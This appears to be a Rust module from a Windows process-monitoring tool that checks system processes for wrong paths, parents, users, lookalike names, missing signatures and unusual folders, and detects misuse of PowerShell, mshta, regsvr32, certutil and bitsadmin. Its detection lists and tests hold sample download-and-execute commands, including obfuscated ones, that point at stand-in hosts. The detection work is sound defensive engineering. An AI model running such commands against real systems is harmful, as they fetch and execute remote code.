use crate::signature::{CHANGED, NONE, NOT_TRUSTED};
use crate::types::{ProcessData, BLANK};
use rayon::prelude::*;
use std::borrow::Cow;
use std::sync::LazyLock;
use windows::Win32::System::SystemInformation::GetSystemWindowsDirectoryW;

// Static flag messages to avoid repeated allocations
mod flags {
    // System process flags
    pub const SYSTEM_HAS_PATH: &str = "System process should not have a path";
    pub const SYSTEM_HAS_PARENT: &str =
        "System process should not have a parent (PPID should be 0)";

    // SMSS flags
    pub const SMSS_WRONG_PATH: &str = "SMSS should run from System32";
    pub const SMSS_WRONG_PARENT: &str = "SMSS parent should be System";
    pub const SMSS_WRONG_USER: &str = "SMSS should run as NT AUTHORITY\\SYSTEM";

    // CSRSS flags
    pub const CSRSS_WRONG_PATH: &str = "CSRSS should run from System32";
    pub const CSRSS_WRONG_USER: &str = "CSRSS should run as NT AUTHORITY\\SYSTEM";
    pub const CSRSS_HAS_PARENT: &str = "CSRSS parent should not be visible (smss.exe exits)";

    // WinInit flags
    pub const WININIT_WRONG_PATH: &str = "WinInit should run from System32";
    pub const WININIT_WRONG_USER: &str = "WinInit should run as NT AUTHORITY\\SYSTEM";
    pub const WININIT_HAS_PARENT: &str = "WinInit parent should not be visible (smss.exe exits)";

    // Services flags
    pub const SERVICES_WRONG_PATH: &str = "Services should run from System32";
    pub const SERVICES_WRONG_PARENT: &str = "Services parent should be WinInit";
    pub const SERVICES_WRONG_USER: &str = "Services should run as NT AUTHORITY\\SYSTEM";

    // LSASS flags
    pub const LSASS_WRONG_PATH: &str = "LSASS should run from System32";
    pub const LSASS_WRONG_PARENT: &str = "LSASS parent should be WinInit";
    pub const LSASS_WRONG_USER: &str = "LSASS should run as NT AUTHORITY\\SYSTEM";

    // LSAISO flags
    pub const LSAISO_WRONG_PATH: &str = "LSAISO should run from System32";
    pub const LSAISO_WRONG_PARENT: &str = "LSAISO parent should be WinInit";
    pub const LSAISO_WRONG_USER: &str = "LSAISO should run as NT AUTHORITY\\SYSTEM";

    // SvcHost flags
    pub const SVCHOST_WRONG_PATH: &str = "SvcHost should run from System32";
    pub const SVCHOST_WRONG_PARENT: &str = "SvcHost parent should be Services";
    pub const SVCHOST_NO_K_PARAM: &str = "SvcHost should have -k parameter in command line";

    // Explorer flags
    pub const EXPLORER_WRONG_PATH: &str =
        "Explorer should run from Windows directory (not System32)";
    pub const EXPLORER_WRONG_USER: &str = "Explorer should not run as SYSTEM";

    // WinLogon flags
    pub const WINLOGON_WRONG_PATH: &str = "WinLogon should run from System32";
    pub const WINLOGON_WRONG_USER: &str = "WinLogon should run as NT AUTHORITY\\SYSTEM";
    pub const WINLOGON_HAS_PARENT: &str = "WinLogon parent should not be visible (smss.exe exits)";

    // RuntimeBroker flags
    pub const RUNTIMEBROKER_WRONG_PATH: &str = "RuntimeBroker should run from System32";
    pub const RUNTIMEBROKER_WRONG_PARENT: &str = "RuntimeBroker parent should be svchost.exe";
    pub const RUNTIMEBROKER_WRONG_USER: &str = "RuntimeBroker should not run as SYSTEM";

    // TaskHostW flags
    pub const TASKHOSTW_WRONG_PATH: &str = "TaskHostW should run from System32";
    pub const TASKHOSTW_WRONG_PARENT: &str = "TaskHostW parent should be svchost.exe";

    // Signature
    pub const FILE_CHANGED: &str = "The program file was changed after it was signed";
    pub const NOT_SIGNED: &str = "Windows program without a valid signature";

    // Unusual folders
    pub const IN_TEMP: &str = "Runs from a temporary folder";
    pub const IN_DOWNLOADS: &str = "Runs from a download folder";
    pub const IN_PUBLIC: &str = "Runs from the Public folder, which all users can change";
    pub const IN_RECYCLE_BIN: &str = "Runs from the recycle bin";
    pub const IN_PERFLOGS: &str = "Runs from the PerfLogs folder";

    // Suspicious commands
    pub const POWERSHELL_ENCODED: &str = "PowerShell runs an encoded command";
    pub const POWERSHELL_DOWNLOAD: &str = "PowerShell downloads and runs code";
    pub const MSHTA_SCRIPT: &str = "MSHTA runs a script from the web or the command line";
    pub const REGSVR32_SCRIPT: &str = "Regsvr32 runs a script from the network";
    pub const RUNDLL32_SCRIPT: &str = "Rundll32 runs a script from the command line";
    pub const CERTUTIL_DOWNLOAD: &str = "Certutil downloads a file";
    pub const BITSADMIN_DOWNLOAD: &str = "BITSAdmin transfers a file";
    pub const WMIC_SCRIPT: &str = "WMIC runs a script from the network";
}

/// The Windows folder of this computer in lower case, such as `c:\windows`
static WINDOWS_FOLDER: LazyLock<String> = LazyLock::new(|| {
    let mut buffer = [0u16; 260];
    // The environment variable %SystemRoot% could have been changed, so Windows itself is asked
    let length = unsafe { GetSystemWindowsDirectoryW(Some(&mut buffer)) } as usize;
    if length == 0 || length >= buffer.len() {
        return "c:\\windows".to_string();
    }
    String::from_utf16_lossy(&buffer[..length])
        .trim_end_matches('\\')
        .to_lowercase()
});

/// Bring a lower-case path into the usual form. Windows gives some of its own processes a path
/// such as `\SystemRoot\System32\smss.exe`.
fn usual_path(path: String) -> String {
    if let Some(rest) = path.strip_prefix("\\systemroot\\") {
        return format!("{}\\{rest}", *WINDOWS_FOLDER);
    }
    for prefix in ["\\\\?\\", "\\??\\"] {
        if let Some(rest) = path.strip_prefix(prefix) {
            return rest.to_string();
        }
    }
    path
}

/// Pre-computed lowercase strings for efficient comparison
struct ProcessContext<'a> {
    pdata: &'a ProcessData,
    path_lower: Cow<'a, str>,
    pname_lower: Cow<'a, str>,
    ppid_name_lower: Cow<'a, str>,
}

impl<'a> ProcessContext<'a> {
    #[inline]
    fn new(pdata: &'a ProcessData) -> Self {
        Self {
            pdata,
            path_lower: Cow::Owned(usual_path(pdata.ppath.to_lowercase())),
            pname_lower: Cow::Owned(pdata.pname.to_lowercase()),
            ppid_name_lower: Cow::Owned(pdata.ppid_name.to_lowercase()),
        }
    }

    #[inline]
    /// Whether the program is directly in this folder below the Windows folder. Comparing the
    /// whole path also finds imitations, such as `C:\Users\Public\System32\svchost.exe`.
    fn is_in(&self, folder: &str) -> bool {
        self.path_lower.rsplit_once('\\').is_some_and(|(found, _)| {
            found
                .strip_prefix(WINDOWS_FOLDER.as_str())
                .is_some_and(|below| below == folder)
        })
    }

    #[inline]
    fn is_system_user(&self) -> bool {
        self.pdata.puser == "NT AUTHORITY\\SYSTEM"
    }

    // Without administrator rights, many details of other accounts' processes cannot be read.
    // The checks below only report details that are known to be wrong.

    #[inline]
    fn is_outside_system32(&self) -> bool {
        is_known(&self.pdata.ppath) && !self.is_in("\\system32")
    }

    #[inline]
    fn is_other_user(&self) -> bool {
        is_known(&self.pdata.puser) && !self.is_system_user()
    }

    #[inline]
    fn has_other_parent(&self, name: &str) -> bool {
        is_known(&self.pdata.ppid_name) && self.ppid_name_lower != name
    }
}

/// Whether a detail of a process could be read
pub fn is_known(value: &str) -> bool {
    !value.is_empty() && value != BLANK
}

/// Run Hunt Evil checks on all processes using parallel iteration
pub fn run_huntevil_checks(process_list: Vec<ProcessData>) -> Vec<ProcessData> {
    process_list
        .into_par_iter()
        .map(|mut pdata| {
            pdata.hunt_flags = check_process(&pdata);
            pdata
        })
        .collect()
}

/// Check a single process for anomalies
fn check_process(pdata: &ProcessData) -> Vec<String> {
    let ctx = ProcessContext::new(pdata);

    let mut flags = match ctx.pname_lower.as_ref() {
        "system" => check_system_process(&ctx),
        "smss.exe" => check_smss_process(&ctx),
        "csrss.exe" => check_csrss_process(&ctx),
        "wininit.exe" => check_wininit_process(&ctx),
        "services.exe" => check_services_process(&ctx),
        "lsass.exe" => check_lsass_process(&ctx),
        "lsaiso.exe" => check_lsaiso_process(&ctx),
        "svchost.exe" => check_svchost_process(&ctx),
        "explorer.exe" => check_explorer_process(&ctx),
        "winlogon.exe" => check_winlogon_process(&ctx),
        "runtimebroker.exe" => check_runtimebroker_process(&ctx),
        "taskhostw.exe" => check_taskhostw_process(&ctx),
        name => check_lookalike(name),
    };
    if let Some(flag) = check_command(&ctx.pname_lower, &pdata.cmdline.to_lowercase()) {
        push_flag(&mut flags, flag);
    }
    match pdata.signature.as_str() {
        CHANGED => push_flag(&mut flags, flags::FILE_CHANGED),
        // These programs are always signed. If the signature is in a catalog, a changed file
        // looks like one that was never signed.
        NONE | NOT_TRUSTED if IMITATED.contains(&ctx.pname_lower.as_ref()) => {
            push_flag(&mut flags, flags::NOT_SIGNED)
        }
        _ => {}
    }
    // Patrolman itself is often started from the download folder
    if pdata.pid != std::process::id() {
        if let Some(flag) = check_folder(&ctx.path_lower) {
            push_flag(&mut flags, flag);
        }
    }
    flags
}

/// Check for folders that hardly any installed program runs from, but malware often does,
/// because every user can write to them. The path is in lower case.
fn check_folder(path: &str) -> Option<&'static str> {
    let in_windows_temp = path
        .strip_prefix(WINDOWS_FOLDER.as_str())
        .is_some_and(|below| below.starts_with("\\temp\\"));
    if in_windows_temp || path.contains("\\appdata\\local\\temp\\") {
        return Some(flags::IN_TEMP);
    }
    let (_, below_drive) = path.split_once(":\\")?;
    let folders: Vec<&str> = below_drive.split('\\').collect();
    match folders[..folders.len() - 1] {
        ["temp" | "tmp", ..] => Some(flags::IN_TEMP),
        ["users", _, "downloads", ..] => Some(flags::IN_DOWNLOADS),
        ["users", "public", ..] => Some(flags::IN_PUBLIC),
        ["$recycle.bin", ..] => Some(flags::IN_RECYCLE_BIN),
        ["perflogs", ..] => Some(flags::IN_PERFLOGS),
        _ => None,
    }
}

/// Check for Windows programs that are often misused to download or run code. Name and command
/// line are in lower case.
fn check_command(name: &str, command: &str) -> Option<&'static str> {
    let has = |parts: &[&str]| parts.iter().any(|part| command.contains(part));
    // An option such as /transfer, which can also start with a hyphen
    let has_option = |name: &str| {
        arguments(command).any(|argument| argument.strip_prefix(['/', '-']) == Some(name))
    };
    let has_url = has(&["http://", "https://", "ftp://"]);

    match name {
        "powershell.exe" | "pwsh.exe" => {
            if has_encoded_command(command) {
                Some(flags::POWERSHELL_ENCODED)
            } else if downloads_and_runs(command) {
                Some(flags::POWERSHELL_DOWNLOAD)
            } else {
                None
            }
        }
        "mshta.exe" => {
            has(&["http:", "https:", "javascript:", "vbscript:"]).then_some(flags::MSHTA_SCRIPT)
        }
        "regsvr32.exe" => has_network_value(command, "i:").then_some(flags::REGSVR32_SCRIPT),
        "rundll32.exe" => has(&["javascript:", "vbscript:"]).then_some(flags::RUNDLL32_SCRIPT),
        "certutil.exe" => (has_url && (has_option("urlcache") || has_option("verifyctl")))
            .then_some(flags::CERTUTIL_DOWNLOAD),
        "bitsadmin.exe" => (has_url && (has_option("transfer") || has_option("addfile")))
            .then_some(flags::BITSADMIN_DOWNLOAD),
        "wmic.exe" => has_network_value(command, "format:").then_some(flags::WMIC_SCRIPT),
        _ => None,
    }
}

/// The parts of a command line between spaces, without quotes around them
fn arguments(command: &str) -> impl Iterator<Item = &str> {
    command
        .split_whitespace()
        .map(|argument| argument.trim_matches(['"', '\'']))
}

/// Whether an option such as `/i:` has a web address or a network folder as its value
fn has_network_value(command: &str, option: &str) -> bool {
    arguments(command)
        .filter_map(|argument| argument.strip_prefix(['/', '-'])?.strip_prefix(option))
        .map(|value| value.trim_start_matches(['"', '\'']))
        .any(|value| {
            ["http:", "https:", "ftp:", "\\\\"]
                .iter()
                .any(|start| value.starts_with(start))
        })
}

/// Whether PowerShell gets its command in Base64. All options can be shortened, so this is
/// also `-enc` or `-e`.
fn has_encoded_command(command: &str) -> bool {
    let mut arguments = arguments(command);
    while let Some(argument) = arguments.next() {
        // PowerShell takes long dashes for hyphens
        let Some(option) = argument.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}'])
        else {
            if argument.ends_with(".ps1") {
                return false; // the rest belongs to this script
            }
            continue;
        };
        if option.is_empty() {
            continue;
        }
        if "file".starts_with(option) || "command".starts_with(option) {
            return false; // the rest belongs to this script or command
        }
        if "encodedcommand".starts_with(option) || option == "ec" {
            return arguments.next().is_some_and(is_base64);
        }
    }
    false
}

/// Whether a text looks like Base64. Encoded commands have two bytes for each character, so
/// even the shortest ones have some length.
fn is_base64(text: &str) -> bool {
    let digits = text.trim_end_matches('=');
    text.len() >= 8
        && text.len() - digits.len() <= 2
        && digits
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || byte == b'+' || byte == b'/')
}

/// Whether a PowerShell command downloads something and runs text as code
fn downloads_and_runs(command: &str) -> bool {
    // PowerShell ignores backticks within names, so they can hide them
    let command = command.replace('`', "");
    let has_word = |words: &[&str]| {
        command
            .split(|c: char| !c.is_alphanumeric() && c != '-')
            .any(|word| words.contains(&word))
    };
    has_word(&["iex", "invoke-expression"])
        && has_word(&[
            "curl",
            "downloaddata",
            "downloadfile",
            "downloadstring",
            "invoke-restmethod",
            "invoke-webrequest",
            "irm",
            "iwr",
            "wget",
        ])
}

/// Windows programs whose names are often imitated
const IMITATED: [&str; 22] = [
    "audiodg.exe",
    "conhost.exe",
    "csrss.exe",
    "ctfmon.exe",
    "dllhost.exe",
    "explorer.exe",
    "lsaiso.exe",
    "lsass.exe",
    "regsvr32.exe",
    "rundll32.exe",
    "runtimebroker.exe",
    "searchindexer.exe",
    "services.exe",
    "sihost.exe",
    "smss.exe",
    "spoolsv.exe",
    "svchost.exe",
    "taskhost.exe",
    "taskhostw.exe",
    "wininit.exe",
    "winlogon.exe",
    "wmiprvse.exe",
];

/// Check for a name that is easily mistaken for a Windows program, such as scvhost.exe
fn check_lookalike(name: &str) -> Vec<String> {
    if IMITATED.contains(&name) {
        return Vec::new();
    }
    let similar: Vec<&str> = IMITATED
        .into_iter()
        .filter(|known| is_one_change_apart(name, known))
        .collect();
    if similar.is_empty() {
        return Vec::new();
    }
    vec![format!(
        "Name looks like {} but is different",
        similar.join(" or ")
    )]
}

/// Whether one added, missing or different character, or two swapped ones, are the only
/// difference between two texts
fn is_one_change_apart(a: &str, b: &str) -> bool {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    let start = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let (a, b) = (&a[start..], &b[start..]);
    let end = (a.iter().rev().zip(b.iter().rev()))
        .take_while(|(x, y)| x == y)
        .count();
    match (&a[..a.len() - end], &b[..b.len() - end]) {
        ([], [_]) | ([_], []) | ([_], [_]) => true,
        ([a1, a2], [b1, b2]) => a1 == b2 && a2 == b1,
        _ => false,
    }
}

/// Helper to push a static flag - avoids allocation
#[inline]
fn push_flag(flags: &mut Vec<String>, flag: &'static str) {
    flags.push(flag.to_string());
}

/// Check System process (PID 4)
/// - Should have no path (kernel process)
/// - Should have no parent (PPID 0)
fn check_system_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(2);

    if is_known(&ctx.pdata.ppath) {
        push_flag(&mut flags, flags::SYSTEM_HAS_PATH);
    }

    if ctx.pdata.ppid != 0 {
        push_flag(&mut flags, flags::SYSTEM_HAS_PARENT);
    }

    flags
}

/// Check smss.exe (Session Manager)
/// - Path: %SystemRoot%\System32\smss.exe
/// - Parent: System
/// - User: NT AUTHORITY\SYSTEM
fn check_smss_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::SMSS_WRONG_PATH);
    }

    if ctx.has_other_parent("system") {
        push_flag(&mut flags, flags::SMSS_WRONG_PARENT);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::SMSS_WRONG_USER);
    }

    flags
}

/// Check csrss.exe (Client/Server Runtime Subsystem)
/// - Path: %SystemRoot%\System32\csrss.exe
/// - Parent: Should appear as orphan (smss.exe exits after creating it)
/// - User: NT AUTHORITY\SYSTEM
fn check_csrss_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::CSRSS_WRONG_PATH);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::CSRSS_WRONG_USER);
    }

    // Parent should not be visible (smss.exe exits)
    // Allow blank/dash or smss.exe (if captured before exit)
    let parent = ctx.ppid_name_lower.as_ref();
    if !parent.is_empty() && parent != "-" && parent != "smss.exe" {
        push_flag(&mut flags, flags::CSRSS_HAS_PARENT);
    }

    flags
}

/// Check wininit.exe (Windows Initialization)
/// - Path: %SystemRoot%\System32\wininit.exe
/// - Parent: Should appear as orphan (smss.exe exits after creating it)
/// - User: NT AUTHORITY\SYSTEM
/// - Instances: One
fn check_wininit_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::WININIT_WRONG_PATH);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::WININIT_WRONG_USER);
    }

    // Parent should not be visible (smss.exe exits)
    let parent = ctx.ppid_name_lower.as_ref();
    if !parent.is_empty() && parent != "-" && parent != "smss.exe" {
        push_flag(&mut flags, flags::WININIT_HAS_PARENT);
    }

    flags
}

/// Check services.exe (Service Control Manager)
/// - Path: %SystemRoot%\System32\services.exe
/// - Parent: wininit.exe
/// - User: NT AUTHORITY\SYSTEM
/// - Instances: One
fn check_services_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::SERVICES_WRONG_PATH);
    }

    if ctx.has_other_parent("wininit.exe") {
        push_flag(&mut flags, flags::SERVICES_WRONG_PARENT);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::SERVICES_WRONG_USER);
    }

    flags
}

/// Check lsass.exe (Local Security Authority Subsystem Service)
/// - Path: %SystemRoot%\System32\lsass.exe
/// - Parent: wininit.exe
/// - User: NT AUTHORITY\SYSTEM
/// - Instances: One (CRITICAL - multiple instances is highly suspicious)
fn check_lsass_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::LSASS_WRONG_PATH);
    }

    if ctx.has_other_parent("wininit.exe") {
        push_flag(&mut flags, flags::LSASS_WRONG_PARENT);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::LSASS_WRONG_USER);
    }

    flags
}

/// Check lsaiso.exe (LSA Isolated - Credential Guard)
/// - Path: %SystemRoot%\System32\lsaiso.exe
/// - Parent: wininit.exe
/// - User: NT AUTHORITY\SYSTEM
/// - Instances: Zero or One (only present with Credential Guard enabled)
fn check_lsaiso_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::LSAISO_WRONG_PATH);
    }

    if ctx.has_other_parent("wininit.exe") {
        push_flag(&mut flags, flags::LSAISO_WRONG_PARENT);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::LSAISO_WRONG_USER);
    }

    flags
}

/// Check svchost.exe (Service Host)
/// - Path: %SystemRoot%\System32\svchost.exe
/// - Parent: services.exe
/// - User: Varies (SYSTEM, LOCAL SERVICE, NETWORK SERVICE, or user)
/// - Command line should contain -k parameter
fn check_svchost_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::SVCHOST_WRONG_PATH);
    }

    if ctx.has_other_parent("services.exe") {
        push_flag(&mut flags, flags::SVCHOST_WRONG_PARENT);
    }

    // Check for -k parameter in command line
    let cmdline_lower = ctx.pdata.cmdline.to_lowercase();
    if is_known(cmdline_lower.trim())
        && !cmdline_lower.contains("-k")
        && !cmdline_lower.contains("/k")
    {
        push_flag(&mut flags, flags::SVCHOST_NO_K_PARAM);
    }

    flags
}

/// Check explorer.exe (Windows Explorer)
/// - Path: %SystemRoot%\explorer.exe (NOT System32!)
/// - Parent: userinit.exe (which exits, so appears as orphan)
/// - User: Logged-on user (should NOT be SYSTEM)
fn check_explorer_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(2);

    // Explorer should be in Windows directory, NOT System32. SysWOW64 has the 32-bit version.
    if is_known(&ctx.pdata.ppath) && !ctx.is_in("") && !ctx.is_in("\\syswow64") {
        push_flag(&mut flags, flags::EXPLORER_WRONG_PATH);
    }

    // Explorer should not run as SYSTEM
    if ctx.is_system_user() {
        push_flag(&mut flags, flags::EXPLORER_WRONG_USER);
    }

    flags
}

/// Check winlogon.exe (Windows Logon)
/// - Path: %SystemRoot%\System32\winlogon.exe
/// - Parent: Should appear as orphan (smss.exe exits)
/// - User: NT AUTHORITY\SYSTEM
fn check_winlogon_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::WINLOGON_WRONG_PATH);
    }

    if ctx.is_other_user() {
        push_flag(&mut flags, flags::WINLOGON_WRONG_USER);
    }

    // Parent should not be visible (smss.exe exits)
    let parent = ctx.ppid_name_lower.as_ref();
    if !parent.is_empty() && parent != "-" && parent != "smss.exe" {
        push_flag(&mut flags, flags::WINLOGON_HAS_PARENT);
    }

    flags
}

/// Check RuntimeBroker.exe (Runtime Broker for UWP apps)
/// - Path: %SystemRoot%\System32\RuntimeBroker.exe
/// - Parent: svchost.exe
/// - User: Logged-on user (should NOT be SYSTEM)
fn check_runtimebroker_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(3);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::RUNTIMEBROKER_WRONG_PATH);
    }

    if ctx.has_other_parent("svchost.exe") {
        push_flag(&mut flags, flags::RUNTIMEBROKER_WRONG_PARENT);
    }

    // RuntimeBroker typically runs as logged-on user, not SYSTEM
    if ctx.is_system_user() {
        push_flag(&mut flags, flags::RUNTIMEBROKER_WRONG_USER);
    }

    flags
}

/// Check taskhostw.exe (Task Host Window)
/// - Path: %SystemRoot%\System32\taskhostw.exe
/// - Parent: svchost.exe
/// - User: Varies (can be user or service accounts)
fn check_taskhostw_process(ctx: &ProcessContext) -> Vec<String> {
    let mut flags = Vec::with_capacity(2);

    if ctx.is_outside_system32() {
        push_flag(&mut flags, flags::TASKHOSTW_WRONG_PATH);
    }

    if ctx.has_other_parent("svchost.exe") {
        push_flag(&mut flags, flags::TASKHOSTW_WRONG_PARENT);
    }

    flags
}

#[cfg(test)]
mod tests {
    use super::*;

    const CHECKED: [&str; 12] = [
        "System",
        "smss.exe",
        "csrss.exe",
        "wininit.exe",
        "services.exe",
        "lsass.exe",
        "lsaiso.exe",
        "svchost.exe",
        "explorer.exe",
        "winlogon.exe",
        "RuntimeBroker.exe",
        "taskhostw.exe",
    ];

    fn process(pname: &str) -> ProcessData {
        ProcessData {
            pname: pname.to_string(),
            ..Default::default()
        }
    }

    #[test]
    fn details_that_could_not_be_read_are_not_flagged() {
        for name in CHECKED {
            assert_eq!(
                check_process(&process(name)),
                Vec::<String>::new(),
                "{name}"
            );
            let empty = ProcessData {
                ppid_name: String::new(),
                ppath: String::new(),
                puser: String::new(),
                cmdline: String::new(),
                ..process(name)
            };
            assert_eq!(check_process(&empty), Vec::<String>::new(), "{name}");
        }
    }

    #[test]
    fn wrong_details_are_flagged() {
        for name in CHECKED {
            let wrong = ProcessData {
                ppid: 77,
                ppid_name: "cmd.exe".to_string(),
                ppath: format!("c:\\temp\\{name}"),
                puser: "WORKSTATION\\user".to_string(),
                cmdline: name.to_string(),
                ..process(name)
            };
            let expected = match name {
                "explorer.exe" => 1, // a normal user and any parent are fine
                "System" | "RuntimeBroker.exe" | "taskhostw.exe" => 2,
                _ => 3,
            } + 1; // the temporary folder
            assert_eq!(check_process(&wrong).len(), expected, "{name}");
        }
    }

    fn wrong_path(pname: &str, ppath: &str) -> bool {
        let pdata = ProcessData {
            ppath: ppath.to_string(),
            ..process(pname)
        };
        !check_process(&pdata).is_empty()
    }

    #[test]
    fn lookalike_names_are_flagged() {
        for (name, known) in [
            ("scvhost.exe", "svchost.exe"),
            ("svhost.exe", "sihost.exe or svchost.exe"),
            ("svchosts.exe", "svchost.exe"),
            ("SVCH0ST.EXE", "svchost.exe"),
            ("1sass.exe", "lsass.exe"),
            ("lsasss.exe", "lsass.exe"),
            ("cssrs.exe", "csrss.exe"),
            ("winlogin.exe", "winlogon.exe"),
            ("expl\u{43e}rer.exe", "explorer.exe"), // a Cyrillic letter
            ("svchost.exe ", "svchost.exe"),
        ] {
            assert_eq!(
                check_process(&process(name)),
                [format!("Name looks like {known} but is different")],
                "{name}"
            );
        }
        for name in IMITATED.into_iter().chain([
            "system",
            "registry",
            "lsm.exe",
            "taskmgr.exe",
            "taskhostex.exe",
            "iexplore.exe",
            "service.exe.bak",
            "host.exe",
            "",
            "-",
        ]) {
            assert_eq!(
                check_process(&process(name)),
                Vec::<String>::new(),
                "{name}"
            );
        }
    }

    #[test]
    fn only_the_real_windows_folder_is_accepted() {
        let windows = WINDOWS_FOLDER.to_uppercase();
        for path in [
            format!("{windows}\\System32\\smss.exe"),
            format!("\\\\?\\{windows}\\system32\\smss.exe"),
            format!("\\??\\{windows}\\system32\\smss.exe"),
            "\\SystemRoot\\System32\\smss.exe".to_string(),
        ] {
            assert!(!wrong_path("smss.exe", &path), "{path}");
        }
        for path in [
            "C:\\Users\\Public\\System32\\smss.exe".to_string(),
            "C:\\Temp\\Windows\\System32\\smss.exe".to_string(),
            "\\\\server\\c$\\windows\\system32\\smss.exe".to_string(),
            format!("{windows}\\System32\\Tasks\\smss.exe"),
            format!("{windows}\\SysWOW64\\smss.exe"),
            format!("{windows}2\\System32\\smss.exe"),
            format!("{windows}\\smss.exe"),
            "smss.exe".to_string(),
        ] {
            assert!(wrong_path("smss.exe", &path), "{path}");
        }
        assert!(!wrong_path(
            "explorer.exe",
            &format!("{windows}\\explorer.exe")
        ));
        assert!(!wrong_path(
            "explorer.exe",
            &format!("{windows}\\SysWOW64\\explorer.exe")
        ));
        assert!(wrong_path(
            "explorer.exe",
            &format!("{windows}\\System32\\explorer.exe")
        ));
        assert!(wrong_path(
            "explorer.exe",
            &format!("{windows}\\Temp\\explorer.exe")
        ));
        assert!(wrong_path(
            "explorer.exe",
            "C:\\Users\\Public\\windows\\explorer.exe"
        ));
    }

    fn command(pname: &str, cmdline: &str) -> Vec<String> {
        check_process(&ProcessData {
            cmdline: cmdline.to_string(),
            ..process(pname)
        })
    }

    #[test]
    fn unexpected_signatures_are_flagged() {
        for signature in ["valid", "none", "changed", "not trusted", BLANK] {
            let pdata = ProcessData {
                signature: signature.to_string(),
                ..process("a.exe")
            };
            let expected: &[&str] = match signature {
                "changed" => &[flags::FILE_CHANGED],
                _ => &[],
            };
            assert_eq!(check_process(&pdata), expected, "{signature}");

            let windows_program = ProcessData {
                pname: "Spoolsv.exe".to_string(),
                ..pdata
            };
            let expected: &[&str] = match signature {
                "changed" => &[flags::FILE_CHANGED],
                "none" | "not trusted" => &[flags::NOT_SIGNED],
                _ => &[],
            };
            assert_eq!(check_process(&windows_program), expected, "{signature}");
        }
    }

    #[test]
    fn unusual_folders_are_flagged() {
        let windows = WINDOWS_FOLDER.to_uppercase();
        for (path, flag) in [
            (format!("{windows}\\Temp\\a.exe"), flags::IN_TEMP),
            (
                r"C:\Users\a\AppData\Local\Temp\is-1\a.tmp".to_string(),
                flags::IN_TEMP,
            ),
            (
                r"\\?\C:\USERS\ABCDEF~1\AppData\Local\Temp\a.exe".to_string(),
                flags::IN_TEMP,
            ),
            (r"D:\tmp\a.exe".to_string(), flags::IN_TEMP),
            (
                r"C:\Users\a b\Downloads\tools\a.exe".to_string(),
                flags::IN_DOWNLOADS,
            ),
            (r"C:\Users\Public\a.exe".to_string(), flags::IN_PUBLIC),
            (
                r"C:\$Recycle.Bin\S-1-5-21\$R1.exe".to_string(),
                flags::IN_RECYCLE_BIN,
            ),
            (r"C:\PerfLogs\a.exe".to_string(), flags::IN_PERFLOGS),
        ] {
            let mut pdata = ProcessData {
                ppath: path.clone(),
                ..process("a.exe")
            };
            assert_eq!(check_process(&pdata), [flag], "{path}");
            pdata.pid = std::process::id();
            assert_eq!(check_process(&pdata), Vec::<String>::new(), "{path}");
        }
        for path in [
            r"C:\Program Files\Temp\a.exe",
            r"C:\Program Files\Downloads\a.exe",
            r"C:\Users\a\AppData\Local\Programs\a.exe",
            r"C:\Users\a\AppData\Local\Temporary\a.exe",
            r"C:\Users\downloads\a.exe",
            r"C:\Users\Public.exe",
            r"C:\temp.exe",
            r"C:\a.exe",
            "a.exe",
            "-",
            "",
        ] {
            assert_eq!(check_folder(&path.to_lowercase()), None, "{path}");
        }
    }

    #[test]
    fn suspicious_commands_are_flagged() {
        for (name, cmdline, flag) in [
            (
                "powershell.exe",
                r"powershell -enc ZABpAHIA",
                flags::POWERSHELL_ENCODED,
            ),
            (
                "PowerShell.exe",
                r#""C:\a b\powershell.exe" -NoP -W Hidden -E ZABpAHIAIAAvAHMA"#,
                flags::POWERSHELL_ENCODED,
            ),
            (
                "pwsh.exe",
                r#"pwsh -ExecutionPolicy Bypass /EncodedCommand "ZABpAHIAIAAvAA==""#,
                flags::POWERSHELL_ENCODED,
            ),
            (
                "powershell.exe",
                "powershell \u{2013}ec ZABpAHIA",
                flags::POWERSHELL_ENCODED,
            ),
            (
                "powershell.exe",
                r#"powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://a.example/x')""#,
                flags::POWERSHELL_DOWNLOAD,
            ),
            (
                "powershell.exe",
                r"powershell irm a.example|iex",
                flags::POWERSHELL_DOWNLOAD,
            ),
            (
                "powershell.exe",
                r"powershell I`EX(i`wr a.example)",
                flags::POWERSHELL_DOWNLOAD,
            ),
            (
                "mshta.exe",
                r"mshta https://a.example/x.hta",
                flags::MSHTA_SCRIPT,
            ),
            (
                "MSHTA.EXE",
                r#"mshta VBScript:Execute("x")"#,
                flags::MSHTA_SCRIPT,
            ),
            (
                "regsvr32.exe",
